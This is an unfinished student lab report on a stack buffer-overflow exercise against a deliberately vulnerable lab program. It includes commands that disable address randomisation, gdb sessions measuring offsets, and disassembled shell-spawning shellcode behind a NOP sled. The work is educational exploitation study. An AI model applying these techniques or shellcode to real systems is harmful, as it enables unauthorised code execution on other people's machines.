# Lab 5 Report

## Question 1 - Tasks 1 to 3

## Task 1

**Objective:** understand **shellcode** — machine code that spawns a shell `/bin/sh` when injected via buffer overflow.

The main goal of Task 1 is to verify that the provided shellcode correctly spawns a shell when executed from the stack. This confirms the shellcode works before using it in a buffer overflow exploit.

Before diving into the task, we need to disable certain countermeasures, including address space randomizer via:

```sh
$ sudo sysctl -w kernel.randomize_va_space=0
```

and configuring /bin/sh to link to zsh:

```sh
$ sudo ln -sf /bin/zsh /bin/sh
```

Procedure:

1. Run make to compile call_shellcode.c into two binaries, a32.out and a64.out, compiled with -m32 -z execstack and -z execstack flags respectively.

```
make
```

2. Execute both binaries with (separately):

```sh
./a32.out
./a64.out
```

3. We can observe that a new shell was launched in both cases

COLOCAR IMAGENS

**Conclusion:** The supplied shellcode successfully spawns an interactive shell on both 32-bit and 64-bit builds.

## Task 2

**Objective:** Understand the buffer-overflow vulnerability in `stack.c` and how input from `badfile` overflows the stack buffer in `bof()`.

1. Go to the code project were the Makefile is located `/.../code`.

2. Edit the Makefile value of L1 to correspond to the 100+8*G (G = 3) as asked on the guide.

```Makefile
FLAGS    = -z execstack -fno-stack-protector
FLAGS_32 = -m32
TARGET   = stack-L1 stack-L2 stack-L3 stack-L4 stack-L1-dbg stack-L2-dbg stack-L3-dbg stack-L4-dbg

L1 = 124  # L1 = 100 + 8 * 3
```

3. Compile the stack.c code using the Makefile configuration.

4. Two binaries were created: stack-L1 and stack-L1-dbg (used for debugging purposes).

COLOCAR IMAGENS



## Task 3

WRITE STUFF HERE

```sh
[10/22/25]seed@VM:~/.../code$ make stack-L1
[10/22/25]seed@VM:~/.../code$ touch badfile
[10/22/25]seed@VM:~/.../code$ gdb stack-L1-dbg
```

```c
gdb-peda$ break bof
gdb-peda$ run
gdb-peda$ next
gdb-peda$ p $ebp
$1 = (void *) 0xffffcb58
gdb-peda$ print &buffer
$2 = (char (*)[124]) 0xffffcad4
p/d $1 - (void*)$2
$3 = 132
gdb-peda$ quit
```

So the compiler placed the buffer 132 bytes below %ebp, even though the buffer is only 124 bytes.

That means:
There are 132 − 124 = 8 bytes of padding between the end of the buffer and the saved %ebp.

> [!NOTE]
>
> ra is at %ebf + 4 for 32 bit -> value of "L", in 64-bit x86-64: it’s %rbp and ra is at %rbp + 8
> meaning the offset is 132 + 4 bytes
>

> [!TODO]
> define the value i want the return address to be and place it at offset + L where L = 4 for 32 bit systems


Make badfile only 0x4141414141414141.......

```sh
python3 -c 'print("A"*517)' > badfile
```

Go to buffer declaration again:
```c
gdb-peda$ break bof
gdb-peda$ run
gdb-peda$ next
```
Examine the first 20 bytes

```c
gdb-peda$ x/20c &buffer
0xffffcad4:	0x0	0x0	0x0	0x0	0x22	0x70	0x55	0x56
0xffffcadc:	0x10	0x0	0x0	0x0	0x31	0x70	0x55	0x56
0xffffcae4:	0x74	0xcf	0xff	0xff

```
Examine the first 20 32 bit addresses and the corresponding bytes inside them

```c
gdb-peda$ x/20xw &buffer
0xffffcad4:	0x00000000	0x56557022	0x00000010	0x56557031
0xffffcae4:	0xffffcf74	0xf7ffd590	0xf7fc93e0	0x00000000
0xffffcaf4:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffcb04:	0x00000000	0xf7e18d70	0xf7fb1d20	0x00000000
0xffffcb14:	0xf7dd600c	0xf7ddc311	0xf7ffd590	0xffffcb30
```
Execute strcpy()

```c
gdb-peda$ next
```

See what happened to bytes

```c
gdb-peda$ x/20xw &buffer
0xffffcad4:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcae4:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcaf4:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcb04:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcb14:	0x41414141	0x41414141	0x41414141	0x41414141
```

As we can see 517 bytes above `&buffer[0]` got overwritten with 0x41

```c
gdb-peda$ x/520c &buffer

[...]
0xffffccc4:	0x41	0x41	0x41	0x41	0x41	0x41	0x41	0x41
0xffffcccc:	0x41	0x41	0x41	0x41	0x41	0x41	0x41	0x41
0xffffccd4:	0x41	0x41	0x41	0x41	0x41	0x5	0x2	0x0

```

Knowing that ra is at address `$ebp + 4` which is at `(&buffer[0] + 132) + 4`, ra was also overwritten by the content of badfile


Goal:
Set the return address (ret) to the actual runtime memory address of the shellcode inside the buffer.

Result: It is a very difficult guessing game, one which we didn't happen to win...

New Idea:
If we set the return address (ret) to the NOP sled adjacent to the shellcode, the shellcode will be executed:

Method:

overwrite ret with ebp address given by `gdb + <some_value>` to compensate for the fact that gdb gives us a lower than the real value of ebp because of variables that it pushes to the stack for its own functionality.

Why:

Because at higher adresses than the true ebp value, there is (in order) ra, nop sled, shellcode.

if the true ebp value is greater than the one given in gdb it remains correct that the nop sled and shellcode must be at `ebp address given by gdb + <some_value>`

Atempt 1:


![Exploit failed](./docs/images/logbook5/exploit_failed.jpg)

![Exploit solved](./docs/images/logbook5/exploit_solved.jpg)



```c
gdb-peda$ x/18i 0xffffcb58 + 265
   0xffffcc61:	nop
   0xffffcc62:	nop
   0xffffcc63:	nop
   0xffffcc64:	xor    eax,eax
   0xffffcc66:	push   eax
   0xffffcc67:	push   0x68732f2f
   0xffffcc6c:	push   0x6e69622f
   0xffffcc71:	mov    ebx,esp
   0xffffcc73:	push   eax
   0xffffcc74:	push   ebx
   0xffffcc75:	mov    ecx,esp
   0xffffcc77:	xor    edx,edx
   0xffffcc79:	xor    eax,eax
   0xffffcc7b:	mov    al,0xb
   0xffffcc7d:	int    0x80
   0xffffcc7f:	nop
   0xffffcc80:	nop
   0xffffcc81:	nop

```

to get real addresses and not smaller address due to gdb env variables w ecan:

```sh
[10/24/25]seed@VM:~/.../code$ gdb /home/seed/labs/Lab5/code/stack-L1-dbg
```

```c
gdb-peda$ set env _=/home/seed/labs/Lab5/code/stack-L1-dbg
gdb-peda$ unset env LINES
gdb-peda$ unset env COLUMNS
```

we can then run the buffer overflow and check for addresses to try to locate shellcode:

real addresses

```c
gdb-peda$ x/18i 0xffffcb58 + 265
   0xffffcc71:	nop
   0xffffcc72:	nop
   0xffffcc73:	nop
   0xffffcc74:	xor    eax,eax
   0xffffcc76:	push   eax
   0xffffcc77:	push   0x68732f2f
   0xffffcc7c:	push   0x6e69622f
   0xffffcc81:	mov    ebx,esp
   0xffffcc83:	push   eax
   0xffffcc84:	push   ebx
   0xffffcc85:	mov    ecx,esp
   0xffffcc87:	xor    edx,edx
   0xffffcc89:	xor    eax,eax
   0xffffcc8b:	mov    al,0xb
   0xffffcc8d:	int    0x80
   0xffffcc8f:	nop
   0xffffcc90:	nop
   0xffffcc91:	nop
```
